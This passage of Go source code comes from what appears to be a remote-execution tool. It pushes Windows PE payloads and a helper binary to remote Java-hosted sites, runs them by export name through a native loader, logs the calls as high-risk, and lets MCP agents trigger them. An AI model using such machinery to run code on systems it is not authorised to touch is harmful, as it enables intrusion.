		"action":        []byte("exec_pe"),
		"timeout_ms":    []byte(strconv.FormatUint(uint64(timeoutMS), 10)),
		"helper_bytes":  helperBin,
		"helper_sha256": []byte(helperSHA),
	}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	if strings.TrimSpace(in.StagingPath) != "" {
		layerArgs["staging_dir"] = []byte(strings.TrimSpace(in.StagingPath))
	} else if probe["staging_dir"] != "" {
		layerArgs["staging_dir"] = []byte(probe["staging_dir"])
	}
	if strings.TrimSpace(in.PayloadPath) != "" {
		layerArgs["payload_path"] = []byte(strings.TrimSpace(in.PayloadPath))
	} else {
		layerArgs["payload"] = payload
	}
	if strings.TrimSpace(in.ExportName) != "" {
		layerArgs["export_name"] = []byte(strings.TrimSpace(in.ExportName))
	}
	if in.ArgText != "" {
		layerArgs["arg_text"] = []byte(in.ArgText)
	}
	started := time.Now()
	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.NativeHelperID, javaexec.NativeLoaderVer, layerArgs, timeoutMS+6000)
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.PayloadPath, "allow", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "Native PE execution RPC failed",
			Params:    map[string]any{"payload_path": in.PayloadPath, "export_name": in.ExportName, "arg_text": in.ArgText},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	if in.ArgText != "" {
		if resp.Data == nil {
			resp.Data = make(map[string]any)
		}
		if _, exists := resp.Data["arg_text_supported"]; !exists {
			resp.Data["arg_text_supported"] = "0"
		}
		if _, exists := resp.Data["arg_text_note"]; !exists {
			resp.Data["arg_text_note"] = "NNHP v1 PE mode only carries export_name in the arg frame; PE command-line arg_text is accepted for compatibility and not forwarded to the PE entrypoint"
		}
	}
	m := ntlvStringMap(resp.Data)
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "pe_exec_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
	}
	reqSummary := map[string]any{"platform_id": platID, "payload_path": in.PayloadPath, "payload_len": len(payload), "export_name": in.ExportName}
	if in.ArgText != "" {
		reqSummary["arg_text"] = in.ArgText
	}
	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelNative,
		Action:        "pe",
		Source:        actorSource(actor, "execute_native_pe"),
		PluginID:      javaexec.NativeLoaderPluginID,
		LayerID:       javaexec.NativeHelperID,
		PluginVer:     javaexec.NativeLoaderVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: firstNonEmpty(in.ExportName, in.PayloadPath, platID),
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    time.Since(started).Milliseconds(),
		Truncated:     m["truncated"] == "1",
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, env.TargetSummary, decisionForJavaExecCode(errCode), firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary: "Executed Windows PE via isolated helper", Params: reqSummary, AuthScope: authScope,
		Result: map[string]any{"status": status, "exit_code": m["exit_code"], "error_code": errCode}, HighRisk: true,
	})
	return env, nil
}

func actorSource(actor Actor, mcpName string) string {
	if actor.Type == "mcp" {
		return mcpName
	}
	return "java_exec"
}

func toNTLVMap(in map[string]any) map[string]any {
	out := make(map[string]any, len(in))
	for k, v := range in {
		switch val := v.(type) {
		case string:
			out[k] = []byte(val)
		case []byte:
			out[k] = val
		case bool:
			out[k] = val
		case int:
			out[k] = int32(val)
		case int64:
			out[k] = val
		case float64:
			out[k] = []byte(strconv.FormatFloat(val, 'g', -1, 64))
		case map[string]any:
			out[k] = toNTLVMap(val)
		case []any:
			arr := make([]any, len(val))
			for i, item := range val {
				if m, ok := item.(map[string]any); ok {
					arr[i] = toNTLVMap(m)
				} else {
					arr[i] = []byte(fmt.Sprint(item))
				}
			}
			out[k] = arr
		case nil:
		default:
			out[k] = []byte(fmt.Sprint(val))
		}
	}
	return out
}
